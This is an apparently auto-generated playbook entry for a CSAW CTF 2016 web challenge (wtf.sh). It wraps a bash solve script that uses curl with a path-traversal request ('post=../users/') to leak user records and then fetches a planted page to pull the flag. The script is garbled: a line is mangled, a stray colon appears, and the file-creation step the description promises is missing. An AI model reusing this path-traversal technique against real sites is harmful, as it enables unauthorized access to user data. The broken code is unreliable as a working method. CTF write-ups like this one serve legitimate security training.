# solve2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1946AA137357F5C4`
> Repository: ctfs/write-ups-2016
> Original path: csaw-ctf-2016-quals/web/wtf.sh-150/data/solve2.sh
> Source: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/csaw-ctf-2016-quals/web/wtf.sh-150/data/solve2.sh
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** CSAW CTF 2016 Quals
**Difficulty:** 

## Description

create `solvetest.wtf`, which gets flag, then removes itself

## Concept

create `solvetest.wtf`, which gets flag, then removes itself

## Objective

Use the documented solve2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve2
- web_exploitation

## Tools

curl

## Phases

### analysis: Review the documented script

create `solvetest.wtf`, which gets flag, then removes itself

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve2

Run the documented solve2 script with challenge-specific values.

```bash
HOST="http://localhost:8080"
USERS_LEAK='post.wtf?post=../users/'

curr_line=""

username="Neo"; # we could do this as anyone, Neo is cool

user_line=$(curl "$HOST/$USERS_LEAK" \
    | tail -n+8 | head -n-8 \
    | while read -r line; do
    if [[ $line = '' ]]
    then # End of a user
        echo "${curr_line}";
        curr_line="":
    else
        curr_line="${curr_line}${line}";
    fi
done \
    | grep "$username");
    
user_id=$((grep --only-matching 'user=.*">' | head -c 10 | tail -c 5) .*/dev/null;

curl "${HOST}/solvetest.wtf" | grep --only-matching '<REDACTED_FLAG>'
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ctfs/write-ups-2016`
- Path: `csaw-ctf-2016-quals/web/wtf.sh-150/data/solve2.sh`
- Commit: `c7fa308d7bec1c276edaed93905e8605ed199aaf`
- URL: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/csaw-ctf-2016-quals/web/wtf.sh-150/data/solve2.sh

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
